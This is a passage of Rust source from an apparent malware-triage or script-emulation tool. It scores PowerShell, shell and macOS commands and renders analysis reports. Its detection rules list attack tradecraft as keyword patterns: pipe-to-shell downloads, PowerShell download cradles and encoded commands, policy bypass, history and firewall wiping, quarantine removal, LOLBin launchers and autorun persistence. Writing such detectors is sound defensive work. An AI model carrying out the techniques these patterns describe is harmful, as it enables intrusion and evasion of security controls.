            .iter()
            .any(|warning| warning.starts_with("analysis ended early"))
        || invoked_command_names(snapshot)
            .iter()
            .any(|name| COMMANDS.contains(&name.as_str()))
}

fn rule_input<'a>(kind: InputKind, content: &'a str, snapshot: &HostSnapshot) -> &'a str {
    let has_direct_script_signature = snapshot.script_signatures.iter().any(|record| {
        record
            .sources
            .iter()
            .any(|source| source.name == "input.ps1")
    });
    if kind == InputKind::PowerShellScript && has_direct_script_signature {
        strip_trailing_signature_block(content)
    } else {
        content
    }
}

fn strip_trailing_signature_block(content: &str) -> &str {
    const BEGIN: &str = "# SIG # Begin signature block";
    const END: &str = "# SIG # End signature block";
    let begin_positions = marker_line_positions(content, BEGIN);
    let end_positions = marker_line_positions(content, END);
    if begin_positions.len() != 1 || end_positions.len() != 1 {
        return content;
    }
    let begin = begin_positions[0];
    let end = end_positions[0];
    if end <= begin || !content[end + END.len()..].trim().is_empty() {
        return content;
    }
    let mut start = begin;
    if content[..start].ends_with("\r\n") {
        start -= 2;
    } else if content[..start].ends_with('\n') {
        start -= 1;
    }
    &content[..start]
}

fn marker_line_positions(text: &str, marker: &str) -> Vec<usize> {
    let mut positions = Vec::new();
    let mut offset = 0;
    for line in text.split_inclusive('\n') {
        let line_without_newline = line.strip_suffix('\n').unwrap_or(line);
        let line_without_newline = line_without_newline
            .strip_suffix('\r')
            .unwrap_or(line_without_newline);
        let marker_offset = if line_without_newline == marker {
            Some(0)
        } else if offset == 0
            && line_without_newline
                .strip_prefix('\u{feff}')
                .is_some_and(|line| line == marker)
        {
            Some('\u{feff}'.len_utf8())
        } else {
            None
        };
        if let Some(marker_offset) = marker_offset {
            positions.push(offset + marker_offset);
        }
        offset += line.len();
    }
    positions
}

const fn input_kind_name(kind: InputKind) -> &'static str {
    match kind {
        InputKind::RawCommand => "raw_command",
        InputKind::PowerShellScript => "powershell_script",
        InputKind::BashScript => "bash_script",
        InputKind::LinuxShellScript => "linux_shell_script",
    }
}

fn looks_like_macos_shell(lowercase: &str) -> bool {
    lowercase.contains("launchctl")
        || lowercase.contains("osascript")
        || lowercase.contains("| zsh")
        || lowercase.contains("|zsh")
        || lowercase.contains("| /bin/zsh")
        || lowercase.contains("chmod +x")
        || lowercase.contains("/library/launchagents")
        || lowercase.contains("/library/launchdaemons")
        || lowercase.contains("/applications/")
        || lowercase.contains("com.apple.quarantine")
}

fn looks_like_linux_shell(content: &str, lowercase: &str) -> bool {
    lowercase.starts_with("#!/bin/bash")
        || lowercase.starts_with("#!/bin/sh")
        || lowercase.starts_with("#!/bin/zsh")
        || lowercase.starts_with("#!/usr/bin/env bash")
        || lowercase.starts_with("#!/usr/bin/env sh")
        || lowercase.starts_with("#!/usr/bin/env zsh")
        || lowercase.contains("systemctl")
        || lowercase.contains("crontab")
        || lowercase.contains("apt-get")
        || lowercase.contains("/etc/systemd/")
        || lowercase.contains("/var/spool/cron")
        || lowercase.contains("/proc/")
        || lowercase.contains("curl") && lowercase.contains("| bash")
        || lowercase.contains("wget") && lowercase.contains("| bash")
        || lowercase.contains("curl") && lowercase.contains("| sh")
        || lowercase.contains("wget") && lowercase.contains("| sh")
        || lowercase.contains("${") && !lowercase.contains("${env:")
        || contains_shell_assignment(content)
        || content.contains('\n')
            && (lowercase.contains("export ")
                || lowercase.contains("; then")
                || lowercase.contains("; do")
                || lowercase.contains("\nthen")
                || lowercase.contains("\ndo"))
}

fn looks_like_powershell_script(content: &str, lowercase: &str) -> bool {
    content.trim_start().starts_with('$')
        || lowercase.contains("$env:")
        || lowercase.contains("${env:")
        || lowercase.contains("invoke-webrequest")
        || lowercase.contains("invoke-restmethod")
        || lowercase.contains("invoke-expression")
        || lowercase.contains("set-content")
        || lowercase.contains("start-process")
        || lowercase.contains("[system.")
        || lowercase.contains("[text.")
        || lowercase.contains("[environment]::")
}

fn contains_shell_assignment(content: &str) -> bool {
    content
        .split([';', '\n', '\r'])
        .map(str::trim_start)
        .filter_map(|segment| segment.split_whitespace().next())
        .any(|word| {
            let Some((name, _)) = word.split_once('=') else {
                return false;
            };
            !name.is_empty()
                && name.chars().enumerate().all(|(index, ch)| {
                    ch == '_' || ch.is_ascii_alphanumeric() && (index > 0 || !ch.is_ascii_digit())
                })
        })
}

fn prefilter_benign_report(
    kind: &str,
    size: usize,
    prefilter: PrefilterResult,
    mode: AnalysisMode,
) -> AnalysisReport {
    AnalysisReport {
        schema_version: REPORT_SCHEMA_VERSION.into(),
        analysis_mode: mode,
        analysis_status: AnalysisStatus::PrefilterOnly,
        host_platform: if kind == "bash_script" {
            HostPlatform::MacOs
        } else if kind == "linux_shell_script" {
            HostPlatform::Linux
        } else {
            HostPlatform::Windows
        },
        input: InputSummary {
            kind: kind.into(),
            size,
            sha256: None,
        },
        verdict: Verdict::Benign,
        risk: RiskAssessment {
            score: 0,
            level: RiskLevel::None,
        },
        confidence: Confidence {
            score: 100,
            completeness: 0.0,
            unsupported_operations: 0,
            limits_reached: 0,
        },
        findings: Vec::new(),
        trace: Vec::new(),
        iocs: Vec::new(),
        artifacts: Vec::new(),
        virtual_files: Vec::new(),
        virtual_directories: Vec::new(),
        binary_inspections: Vec::new(),
        script_signatures: Vec::new(),
        causal_edges: Vec::new(),
        network_urls: Vec::new(),
        network_activity: Vec::new(),
        safe_network_urls: Vec::new(),
        warnings: Vec::new(),
        steps_used: 0,
        prefilter,
    }
}

#[must_use]
pub fn render_human(report: &AnalysisReport) -> String {
    let mut output = String::new();
    writeln!(
        output,
        "Verdict: {:?}\nAnalysis: {:?} ({:?})\nRisk: {} / 100 ({:?})\nConfidence: {} / 100 ({:.0}% complete)",
        report.verdict,
        report.analysis_status,
        report.analysis_mode,
        report.risk.score,
        report.risk.level,
        report.confidence.score,
        report.confidence.completeness * 100.0
    ).expect("writing to a String cannot fail");
    writeln!(
        output,
        "Findings: {}  IOCs: {}  Artifacts: {}  Virtual files: {}",
        report.findings.len(),
        report.iocs.len(),
        report.artifacts.len(),
        report.virtual_files.len()
    )
    .expect("writing to a String cannot fail");
    if report.analysis_status == AnalysisStatus::PrefilterOnly {
        output.push_str("Prefilter: no known signals; hashing and emulation skipped\n");
    }

    if !report.findings.is_empty() {
        output.push_str("\nFindings\n");
        for finding in &report.findings {
            writeln!(
                output,
                "- [{:?}] {} (+{}): {}",
                finding.severity, finding.rule_id, finding.score, finding.title
            )
            .expect("writing to a String cannot fail");
            for evidence in &finding.evidence {
                writeln!(output, "  evidence: {evidence}")
                    .expect("writing to a String cannot fail");
            }
        }
    }
    if !report.iocs.is_empty() {
        output.push_str("\nIOCs\n");
        for ioc in &report.iocs {
            writeln!(output, "- {:?}: {} ({})", ioc.kind, ioc.value, ioc.source)
                .expect("writing to a String cannot fail");
        }
    }
    if !report.virtual_files.is_empty() {
        output.push_str("\nVirtual files\n");
        for file in &report.virtual_files {
            writeln!(
                output,
                "- {} ({} bytes, sha256 {})",
                file.path, file.size, file.sha256
            )
            .expect("writing to a String cannot fail");
        }
    }
    if !report.binary_inspections.is_empty() {
        output.push_str("\nBinary inspections\n");
        for record in &report.binary_inspections {
            let inspection = &record.inspection;
            write!(
                output,
                "- {:?} {:?} {} bytes, sha256 {}",
                inspection.format, inspection.kind, inspection.original_size, inspection.sha256
            )
            .expect("writing to a String cannot fail");
            if !inspection.architectures.is_empty() {
                write!(output, " [{}]", inspection.architectures.join(", "))
                    .expect("writing to a String cannot fail");
            }
            if inspection.status == InspectionStatus::Partial {
                output.push_str(" (partial)");
            }
            output.push('\n');
        }
    }
    render_script_signatures_human(&mut output, &report.script_signatures);
    render_network_activity_human(&mut output, &report.network_activity);
    if !report.safe_network_urls.is_empty() {
        output.push_str("\nConfigured safe network sources used\n");
        for url in &report.safe_network_urls {
            writeln!(output, "- {url}").expect("writing to a String cannot fail");
        }
    }
    render_analysis_gaps_human(&mut output, &report.confidence);
    render_warnings_human(&mut output, &report.warnings);
    output
}

fn render_network_activity_human(output: &mut String, activities: &[NetworkActivity]) {
    if activities.is_empty() {
        return;
    }
    output.push_str("\nNetwork activity\n");
    for activity in activities {
        write!(
            output,
            "- {:?} {} {} ({})",
            activity.outcome, activity.method, activity.url, activity.origin
        )
        .expect("writing to a String cannot fail");
        if let Some(status) = activity.status {
            write!(output, " status={status}").expect("writing to a String cannot fail");
        }
        if let Some(bytes) = activity.response_bytes {
            write!(output, " bytes={bytes}").expect("writing to a String cannot fail");
        }
        if let Some(error) = &activity.error {
            write!(output, " error={error}").expect("writing to a String cannot fail");
        }
        output.push('\n');
    }
}

fn render_warnings_human(output: &mut String, warnings: &[String]) {
    const SHOWN: usize = 10;
    if warnings.is_empty() {
        return;
    }
    output.push_str("\nWarnings\n");
    for warning in warnings.iter().take(SHOWN) {
        writeln!(output, "- {warning}").expect("writing to a String cannot fail");
    }
    if warnings.len() > SHOWN {
        writeln!(output, "- ... and {} more", warnings.len() - SHOWN)
            .expect("writing to a String cannot fail");
    }
}

fn render_analysis_gaps_human(output: &mut String, confidence: &Confidence) {
    if confidence.unsupported_operations > 0 || confidence.limits_reached > 0 {
        writeln!(
            output,
            "\nAnalysis gaps: {} unsupported operation(s), {} limit event(s)",
            confidence.unsupported_operations, confidence.limits_reached
        )
        .expect("writing to a String cannot fail");
    }
}

fn render_script_signatures_human(output: &mut String, records: &[ScriptSignatureRecord]) {
    if records.is_empty() {
        return;
    }
    output.push_str("\nPowerShell signatures\n");
    for record in records {
        let inspection = &record.inspection;
        write!(
            output,
            "- {:?} .{} sha256 {}",
            inspection.status, inspection.extension, record.sha256
        )
        .expect("writing to a String cannot fail");
        if let Some(signer) = inspection.signers.first() {
            if !signer.subject.is_empty() {
                write!(output, " signer={}", signer.subject)
                    .expect("writing to a String cannot fail");
            }
        }
        if inspection.timestamp.present {
            output.push_str(" timestamped");
        }
        output.push('\n');
    }
}

#[allow(clippy::too_many_lines)]
fn evaluate_rules(
    input: &str,
    snapshot: &HostSnapshot,
    safe_sources: &SafeSourcePolicy,
) -> Vec<Finding> {
    let mut findings = Vec::new();
    let lowercase = input.to_ascii_lowercase();
    add_script_signature_findings(&mut findings, snapshot);
    let safe_urls = snapshot
        .network_activity
        .iter()
        .flat_map(network_activity_urls)
        .filter(|url| safe_sources.is_safe(url))
        .map(str::to_owned)
        .collect::<BTreeSet<_>>();
    let causal_adjacency = causal_adjacency(snapshot);
    let causal_execution_chains =
        causal_execution_chains(&causal_adjacency, snapshot.network_activity.len());
    let trusted_remote_msi =
        safely_sourced_network_process(snapshot, safe_sources, &["msiexec", "msiexec.exe"]);
    let trusted_remote_script_host = safely_sourced_network_process(
        snapshot,
        safe_sources,
        &[
            "mshta",
            "mshta.exe",
            "wscript",
            "wscript.exe",
            "cscript",
            "cscript.exe",
        ],
    );
    if !safe_urls.is_empty() {
        findings.push(Finding {
            rule_id: "source.safe-network".into(),
            title: "Network activity uses a configured safe source".into(),
            severity: Severity::Info,
            score: 0,
            evidence: safe_urls.iter().cloned().collect(),
        });
    }

    add_text_rule(
        &mut findings,
        &lowercase,
        "powershell.encoded-command",
        "PowerShell encoded command",
        Severity::High,
        22,
        &["-encodedcommand", " -enc ", " -e "],
    );
    add_text_rule(
        &mut findings,
        &lowercase,
        "powershell.defense-evasion-flags",
        "PowerShell launched with hidden or policy-bypass options",
        Severity::Medium,
        5,
        &[
            "-executionpolicy bypass",
            "-ep bypass",
            "-windowstyle hidden",
            "-w hidden",
            "-noninteractive",
            "-noni",
        ],
    );
    add_text_rule(
        &mut findings,
        &lowercase,
        "linux.privilege-wrapper",
        "Linux privilege or detached-execution wrapper used",
        Severity::Low,
        4,
        &["sudo ", "nohup ", "setsid ", "chroot "],
    );
    add_text_rule(
        &mut findings,
        &lowercase,
        "linux.security-evasion",
        "Linux security controls or audit history modified",
        Severity::High,
        20,
        &[
            "history -c",
            "unset histfile",
            "iptables -f",
            "nft flush ruleset",
            "ufw disable",
            "setenforce 0",
            "chattr +i",
        ],
    );
    add_text_rule(
        &mut findings,
        &lowercase,
        "launcher.lolbin",
        "Windows native launcher or execution proxy used",
        Severity::Low,
        4,
        &["mshta", "rundll32", "regsvr32", "wscript", "cscript"],
    );
    add_text_rule(
        &mut findings,
        &lowercase,
        "macos.script-automation",
        "macOS AppleScript execution used",
        Severity::Medium,
        8,
        &["osascript", "do shell script"],
    );
    add_text_rule(
        &mut findings,
        &lowercase,
        "macos.security-bypass",
        "macOS quarantine or application security controls modified",
        Severity::High,
        20,
        &[
            "xattr -d com.apple.quarantine",
            "xattr -dr com.apple.quarantine",
            "spctl --master-disable",
        ],
    );
    add_text_rule(
        &mut findings,
        &lowercase,
        "powershell.download-cradle",
        "PowerShell download or remote execution cradle used",
        Severity::Medium,
        5,
        &[
            "invoke-webrequest",
            "invoke-restmethod",
            "downloadfile",
            "downloadstring",
            "net.webclient",
            "net.webrequest",
        ],
    );
    add_text_rule(
        &mut findings,
        &lowercase,
        "indicator.defanged-network",
        "Published payload contains a defanged network indicator",
        Severity::Low,
        4,
        &["hxxp", "[.]", "[:]"],
    );
    let deobfuscated = lowercase.replace('^', "");
    if deobfuscated.contains("%comspec%")
        && deobfuscated.contains("for /f")
        && deobfuscated.contains("finger")
    {
        findings.push(Finding {
            rule_id: "cmd.remote-command-substitution".into(),
            title: "Obfuscated cmd loop executes commands retrieved from a remote service".into(),
            severity: Severity::Critical,
            score: 50,
            evidence: vec![
                "input combines COMSPEC, FOR /F command substitution, finger, and caret obfuscation"
                    .into(),
            ],
        });
    }
    let finger_evidence = snapshot
        .network_activity
        .iter()
        .filter(|activity| activity.url.starts_with("finger://"))
        .map(|activity| format!("{} {}", activity.method, activity.url))
        .collect::<Vec<_>>();
    if lowercase.contains("finger") && lowercase.contains('@') && !finger_evidence.is_empty() {
        findings.push(Finding {
            rule_id: "network.finger-download".into(),
            title: "Finger protocol was used to retrieve a remote stage".into(),
            severity: Severity::Critical,
            score: 45,
            evidence: finger_evidence,
        });
    }
    if (lowercase.contains("rundll32") || lowercase.contains("regsvr32"))
        && lowercase.contains(r"\\")
    {
        findings.push(Finding {
            rule_id: "launcher.remote-unc".into(),
            title: "Windows launcher references a remote UNC payload".into(),
            severity: Severity::Critical,
            score: 50,
            evidence: vec!["input combines a DLL launcher with a UNC path".into()],
        });
    }
    if !trusted_remote_msi
        && lowercase.contains("msiexec")
        && (lowercase.contains("http://")
            || lowercase.contains("https://")
            || lowercase.contains(r"http:\\")
            || lowercase.contains(r"https:\\")
            || lowercase.contains("hxxp"))
    {
        findings.push(Finding {
            rule_id: "installer.remote-msi".into(),
            title: "Windows Installer references a remote package".into(),
            severity: Severity::High,
            score: 45,
            evidence: vec!["input combines msiexec with a remote package location".into()],
        });
        if contains_any(&lowercase, &[" /q", " /qn", " /quiet"]) {
            findings.push(Finding {
                rule_id: "installer.silent-remote-msi".into(),
                title: "Remote MSI installation is configured to run silently".into(),
                severity: Severity::High,
                score: 10,
                evidence: vec!["remote msiexec command includes a quiet-install option".into()],
            });
        }
    }
    if lowercase.contains("conhost")
        && lowercase.contains("--headless")
        && (lowercase.contains("cmd") || lowercase.contains("powershell"))
    {
        findings.push(Finding {
            rule_id: "launcher.headless-conhost".into(),
            title: "Headless Console Host proxies a command interpreter".into(),
            severity: Severity::High,
            score: 30,
            evidence: vec!["input combines conhost --headless with a command interpreter".into()],
        });
    }
    if !trusted_remote_script_host
        && contains_any(&lowercase, &["mshta", "wscript", "cscript"])
        && contains_any(&lowercase, &["http://", "https://", "hxxp"])
    {
        findings.push(Finding {
            rule_id: "launcher.remote-script-host".into(),
            title: "Windows script host executes content from a remote location".into(),
            severity: Severity::Critical,
            score: 45,
            evidence: vec!["input combines a Windows script host with a remote URL".into()],
        });
    }
    if lowercase.contains("davclnt")
        && lowercase.contains("davsetcookie")
        && lowercase.contains("@ssl")
    {
        findings.push(Finding {
            rule_id: "launcher.remote-webdav".into(),
            title: "Rundll32 configures a remote WebDAV resource".into(),
            severity: Severity::Critical,
            score: 50,
            evidence: vec!["input invokes davclnt.dll DavSetCookie with @SSL".into()],
        });
    }
    let downloads = [
        "curl",
        "wget",
        "invoke-webrequest",
        "invoke-restmethod",
        "downloadfile",
        "downloadstring",
        "net.webclient",
        "net.webrequest",
        "(irm ",
        " irm ",
        "(iwr ",
        " iwr ",
    ];
    let executions = [
        "iex",
        "invoke-expression",
        "start-process",
        "powershell -f",
        "powershell.exe -file",
        "rundll32",
        "regsvr32",
        "bash",
        " sh",
        "|sh",
        "zsh",
        "osascript",
        "nohup",
    ];
    // Words in prose are not commands: the text fallback applies only when the
    // emulator ran a known download or execution command, or the input contains
    // unambiguous code syntax.
    let command_context = command_context_observed(snapshot, &lowercase);
    let has_download = command_context && contains_any(&lowercase, &downloads);
    let has_execution = command_context && contains_any(&lowercase, &executions);
    let has_extraction = contains_any(&lowercase, &["expand-archive", "tar.exe", " tar "]);
    let causal_download_evidence = causal_execution_chains
        .iter()
        .map(|chain| format!("network-derived content executed by {}", chain.process))
        .take(10)
        .collect::<Vec<_>>();
    let causal_download_execution = !causal_download_evidence.is_empty();
    let causal_direct_execution_evidence = causal_execution_chains
        .iter()
        .filter(|chain| {
            !chain
                .entities
                .iter()
                .any(|entity| matches!(entity, CausalEntity::VirtualFile { .. }))
        })
        .map(|chain| format!("network-derived stream executed by {}", chain.process))
        .take(10)
        .collect::<Vec<_>>();
    let trusted_download_execution = !causal_execution_chains.is_empty()
        && causal_execution_chains
            .iter()
            .all(|chain| causal_chain_is_safe(snapshot, chain, safe_sources));
    if !trusted_download_execution
        && has_extraction
        && (causal_download_execution || has_download && has_execution)
    {
        findings.push(Finding {
            rule_id: "chain.download-extract-execute".into(),
            title: "Payload downloads, extracts, and executes staged content".into(),
            severity: Severity::Critical,
            score: 45,
            evidence: if causal_download_evidence.is_empty() {
                vec!["input contains download, archive extraction, and execution stages".into()]
            } else {
                causal_download_evidence.clone()
            },
        });
    } else if !trusted_download_execution
        && (!causal_direct_execution_evidence.is_empty() || has_download && has_execution)
    {
        findings.push(Finding {
            rule_id: "chain.download-execute".into(),
            title: "Payload combines remote retrieval with subsequent execution".into(),
            severity: Severity::Critical,
            score: 45,
            evidence: if causal_direct_execution_evidence.is_empty() {
                vec!["input contains both download and execution primitives".into()]
            } else {
                causal_direct_execution_evidence
            },
        });
    }
    let network_evidence = unique_event_evidence(snapshot, EventKind::NetworkIntent);
    if !network_evidence.is_empty() {
        findings.push(Finding {
            rule_id: "behavior.network-intent".into(),
            title: "Payload attempted network access".into(),
            severity: Severity::Low,
            score: 5,
            evidence: network_evidence,
        });
        if !trusted_download_execution
            && contains_any(&lowercase, &["-encodedcommand", " -enc ", " -e "])
        {
            findings.push(Finding {
                rule_id: "powershell.encoded-remote-command".into(),
                title: "Encoded PowerShell decoded into network-capable code".into(),
                severity: Severity::Critical,
                score: 25,
                evidence: vec![
                    "encoded PowerShell produced a modeled network request after decoding".into(),
                ],
            });
        }
        if !trusted_download_execution
            && snapshot
                .trace
                .iter()
                .any(|event| event.kind == EventKind::Decode)
            && contains_any(
                &lowercase,
                &["base64", " bash", "|bash", " zsh", "|zsh", " sh"],
            )
        {
            findings.push(Finding {
                rule_id: "shell.encoded-remote-command".into(),
                title: "Encoded shell content produced network-capable execution".into(),
                severity: Severity::Critical,
                score: 40,
                evidence: vec!["decoded shell content produced a modeled network request".into()],
            });
        }
    }

    let process_evidence = unique_event_evidence(snapshot, EventKind::ProcessIntent);
    if !process_evidence.is_empty() {
        findings.push(Finding {
            rule_id: "behavior.child-process".into(),
            title: "Payload attempted to launch a child process".into(),
            severity: Severity::Low,
            score: 5,
            evidence: process_evidence,
        });
    }

    let remote_proxy_evidence = snapshot
        .trace
        .iter()
        .filter(|event| event.kind == EventKind::ProcessIntent)
        .filter_map(|event| {
            let program = event.data.get("program")?;
            let program = program
                .trim_matches('"')
                .rsplit(['\\', '/'])
                .next()
                .unwrap_or(program)
                .to_ascii_lowercase();
            let command_line = event.data.get("command_line")?.to_ascii_lowercase();
            let proxy = matches!(
                program.as_str(),
                "mshta"
                    | "mshta.exe"
                    | "rundll32"
                    | "rundll32.exe"
                    | "regsvr32"
                    | "regsvr32.exe"
                    | "wscript"
                    | "wscript.exe"
                    | "cscript"
                    | "cscript.exe"
                    | "pcalua"
                    | "pcalua.exe"
            );
            let remote = contains_any(&command_line, &["http://", "https://", "hxxp", r"\\"]);
            (proxy && remote).then(|| event.message.clone())
        })
        .collect::<BTreeSet<_>>()
        .into_iter()
        .take(10)
        .collect::<Vec<_>>();
    if !remote_proxy_evidence.is_empty() {
        findings.push(Finding {
            rule_id: "behavior.remote-execution-proxy".into(),
            title: "Dynamically resolved execution proxy launched remote content".into(),
            severity: Severity::Critical,
            score: 40,
            evidence: remote_proxy_evidence,
        });
    }

    let file_evidence = unique_event_evidence(snapshot, EventKind::FileWrite);
    if !file_evidence.is_empty() {
        findings.push(Finding {
            rule_id: "behavior.file-write".into(),
            title: "Payload created or modified a file".into(),
            severity: Severity::Low,
            score: 3,
            evidence: file_evidence,
        });
    }

    let autorun_evidence =
        autorun_download_evidence(&causal_adjacency, snapshot.network_activity.len());
    if !autorun_evidence.is_empty() {
        findings.push(Finding {
            rule_id: "persistence.autorun-download".into(),
            title: "Network-sourced content was written to a Windows autorun folder".into(),
            severity: Severity::Critical,
            score: 55,
            evidence: autorun_evidence,
        });
    }

    let decode_evidence = unique_event_evidence(snapshot, EventKind::Decode);
    if !decode_evidence.is_empty() {
        findings.push(Finding {
            rule_id: "behavior.decoding".into(),
            title: "Payload decoded or unpacked embedded content".into(),
            severity: Severity::Medium,
            score: 8,
            evidence: decode_evidence,
        });
    }

    let decode_execution_evidence = decode_write_execute_evidence(snapshot, &causal_adjacency);
    if !decode_execution_evidence.is_empty() {
        findings.push(Finding {
            rule_id: "chain.decode-write-execute".into(),
            title: "Decoded content was written and executed".into(),
            severity: Severity::Critical,
            score: 35,
            evidence: decode_execution_evidence,
        });
    }

    let execution_chain_evidence = download_write_execute_evidence(&causal_execution_chains);
    if !trusted_download_execution && !execution_chain_evidence.is_empty() {
        if let Some(finding) = findings.iter_mut().find(|finding| {
            matches!(
                finding.rule_id.as_str(),
                "chain.download-execute" | "chain.download-extract-execute"
            )
        }) {
            finding.evidence.extend(execution_chain_evidence);
        } else {
            findings.push(Finding {
                rule_id: "chain.download-write-execute".into(),
                title: "Downloaded content was written and then executed".into(),
                severity: Severity::Critical,
                score: 45,
                evidence: execution_chain_evidence,
            });
        }
    }

    let invoke_expression = snapshot.trace.iter().find(|event| {
        event
            .message
            .to_ascii_lowercase()
            .contains("invoke-expression")
    });
    if let Some(event) = invoke_expression.filter(|_| !trusted_download_execution) {
        findings.push(Finding {
            rule_id: "powershell.dynamic-execution".into(),
            title: "Dynamically constructed PowerShell was executed".into(),
            severity: Severity::Critical,
            score: 40,
            evidence: vec![event.message.clone()],
        });
    }

    let persistence_evidence = snapshot
        .trace
        .iter()
        .filter(|event| event.kind == EventKind::RegistryWrite)
        .filter(|event| {
            let message = event.message.to_ascii_lowercase();
            message.contains(r"\run") || message.contains(r"\runonce")
        })
        .map(|event| event.message.clone())
        .collect::<Vec<_>>();
    if !persistence_evidence.is_empty() {
        findings.push(Finding {
            rule_id: "behavior.registry-persistence".into(),
            title: "Payload wrote a common autorun registry location".into(),
            severity: Severity::Critical,
            score: 35,
            evidence: persistence_evidence,
        });
    }

    let launchd_evidence = snapshot
        .trace
        .iter()
        .filter(|event| {
            event
                .data
                .get("persistence_kind")
                .is_some_and(|kind| kind == "macos_launchd")
        })
        .map(|event| event.message.clone())
        .collect::<BTreeSet<_>>()
        .into_iter()
        .take(10)
        .collect::<Vec<_>>();
    if !launchd_evidence.is_empty() {
        findings.push(Finding {
            rule_id: "macos.launchd-persistence".into(),
            title: "Payload loaded or modified macOS launchd persistence".into(),
            severity: Severity::Critical,
            score: 40,
            evidence: launchd_evidence,
        });
    }

    let linux_persistence_evidence = snapshot
        .trace
        .iter()
        .filter(|event| {
            event
                .data
                .get("persistence_kind")
                .is_some_and(|kind| kind.starts_with("linux_"))
        })
        .map(|event| event.message.clone())
        .collect::<BTreeSet<_>>()
        .into_iter()
        .take(10)
        .collect::<Vec<_>>();
    if !linux_persistence_evidence.is_empty() {
        findings.push(Finding {
            rule_id: "linux.persistence".into(),
            title: "Payload configured Linux service or scheduled-task persistence".into(),
            severity: Severity::Critical,
            score: 40,
            evidence: linux_persistence_evidence,
        });
    }

    let credential_evidence = snapshot
        .trace
        .iter()
        .filter(|event| {
            event
                .data
                .get("credential_access")
                .is_some_and(|value| value == "true")
        })
        .map(|event| event.message.clone())
        .collect::<BTreeSet<_>>()
        .into_iter()
        .take(10)
        .collect::<Vec<_>>();
    if !credential_evidence.is_empty() {
        findings.push(Finding {
            rule_id: "behavior.credential-access".into(),
            title: "Payload attempted credential authentication or access".into(),
            severity: Severity::High,
            score: 15,
            evidence: credential_evidence,
        });
    }

    findings
}

fn add_script_signature_findings(findings: &mut Vec<Finding>, snapshot: &HostSnapshot) {
    let invalid = snapshot
        .script_signatures
        .iter()
        .filter(|record| record.inspection.status == ScriptSignatureStatus::Invalid)
        .collect::<Vec<_>>();
    if !invalid.is_empty() {
        let hash_mismatch = invalid
            .iter()
            .any(|record| record.inspection.content_digest_valid == Some(false));
        findings.push(Finding {
            rule_id: "powershell.signature-invalid".into(),
            title: if hash_mismatch {
                "PowerShell script changed after it was signed".into()
            } else {
                "PowerShell script has a malformed or invalid signature".into()
            },
            severity: if hash_mismatch {
                Severity::High
            } else {
                Severity::Medium
            },
            score: if hash_mismatch { 20 } else { 10 },
            evidence: invalid
                .into_iter()
                .take(10)
                .map(script_signature_evidence)
                .collect(),
        });
    }

    let valid = snapshot
        .script_signatures
        .iter()
        .filter(|record| record.inspection.status == ScriptSignatureStatus::CryptographicallyValid)
        .take(10)
        .map(script_signature_evidence)
        .collect::<Vec<_>>();
    if !valid.is_empty() {
        findings.push(Finding {
            rule_id: "powershell.signature-valid".into(),
            title: "PowerShell script has valid content and signer cryptography".into(),
            severity: Severity::Info,
            score: 0,
            evidence: valid,
        });
    }

    let untrusted = snapshot
        .script_signatures
        .iter()
        .filter(|record| record.inspection.certificate_chain_valid == Some(false))
        .take(10)
        .map(script_signature_evidence)
        .collect::<Vec<_>>();
    if !untrusted.is_empty() {
        findings.push(Finding {
            rule_id: "powershell.signature-untrusted".into(),
            title: "PowerShell signature certificate chain is not trusted".into(),
            severity: Severity::Low,
            score: 2,
            evidence: untrusted,
        });
    }

    let incomplete = snapshot
        .script_signatures
        .iter()
        .filter(|record| {
            matches!(
                record.inspection.status,
                ScriptSignatureStatus::Parsed
                    | ScriptSignatureStatus::IntegrityValid
                    | ScriptSignatureStatus::Limited
                    | ScriptSignatureStatus::Unsupported
            )
        })
        .take(10)
        .map(script_signature_evidence)
        .collect::<Vec<_>>();
    if !incomplete.is_empty() {
        findings.push(Finding {
            rule_id: "powershell.signature-validation-incomplete".into(),
            title: "PowerShell signature could not be fully validated".into(),
            severity: Severity::Info,
            score: 0,
            evidence: incomplete,
        });
    }
}

fn script_signature_evidence(record: &ScriptSignatureRecord) -> String {
    let sources = record
        .sources
        .iter()
        .map(|source| source.name.as_str())
        .collect::<Vec<_>>()
        .join(", ");
    let signer = record
        .inspection
        .signers
        .first()
        .map(|signer| signer.subject.as_str())
        .filter(|subject| !subject.is_empty())
        .unwrap_or("unknown signer");
    let issues = if record.inspection.issues.is_empty() {
        String::new()
    } else {
        format!(": {}", record.inspection.issues.join("; "))
    };
    format!(
        "{sources} ({:?}, {signer}){issues}",
        record.inspection.status
    )
}

fn add_text_rule(
    findings: &mut Vec<Finding>,
    lowercase_input: &str,
    rule_id: &str,
    title: &str,
    severity: Severity,
    score: u8,
    needles: &[&str],
) {
    let evidence = needles
        .iter()
        .filter(|needle| lowercase_input.contains(**needle))
        .map(|needle| format!("input contains {needle:?}"))
        .collect::<Vec<_>>();
    if !evidence.is_empty() {
        findings.push(Finding {
            rule_id: rule_id.into(),
            title: title.into(),
            severity,
            score,
            evidence,
        });
    }
}

fn contains_any(input: &str, needles: &[&str]) -> bool {
    needles.iter().any(|needle| input.contains(needle))
}

#[derive(Debug, Clone)]
struct CausalExecutionPath {
    start: CausalEntity,
    entities: Vec<CausalEntity>,
    relations: Vec<CausalRelation>,
    process: String,
}

type CausalAdjacency<'a> = BTreeMap<CausalEntity, Vec<&'a CausalEdge>>;

fn causal_adjacency(snapshot: &HostSnapshot) -> CausalAdjacency<'_> {
    let mut adjacency = CausalAdjacency::new();
    for edge in &snapshot.causal_edges {
        adjacency.entry(edge.from.clone()).or_default().push(edge);
    }
    adjacency
}

fn causal_execution_chains(
    adjacency: &CausalAdjacency<'_>,
    network_activity_count: usize,
) -> Vec<CausalExecutionPath> {
    causal_execution_paths(
        adjacency,
        (1..=network_activity_count).map(|id| CausalEntity::NetworkActivity { id }),
    )
}

fn causal_execution_paths(
    adjacency: &CausalAdjacency<'_>,
    starts: impl IntoIterator<Item = CausalEntity>,
) -> Vec<CausalExecutionPath> {
    let mut paths = Vec::new();
    for start in starts {
        let mut stack = vec![(
            start.clone(),
            vec![start.clone()],
            Vec::<CausalRelation>::new(),
        )];
        while let Some((node, entities, relations)) = stack.pop() {
            if entities.len() >= 16 {
                continue;
            }
            for edge in adjacency.get(&node).into_iter().flatten() {
                if entities.contains(&edge.to) {
                    continue;
                }
                let mut next_entities = entities.clone();
                next_entities.push(edge.to.clone());
                let mut next_relations = relations.clone();
                next_relations.push(edge.relation);
                if let CausalEntity::Process { command_line } = &edge.to {
                    if edge.relation == CausalRelation::Executed {
                        paths.push(CausalExecutionPath {
                            start: start.clone(),
                            entities: next_entities,
                            relations: next_relations,
                            process: command_line.clone(),
                        });
                    }
                } else {
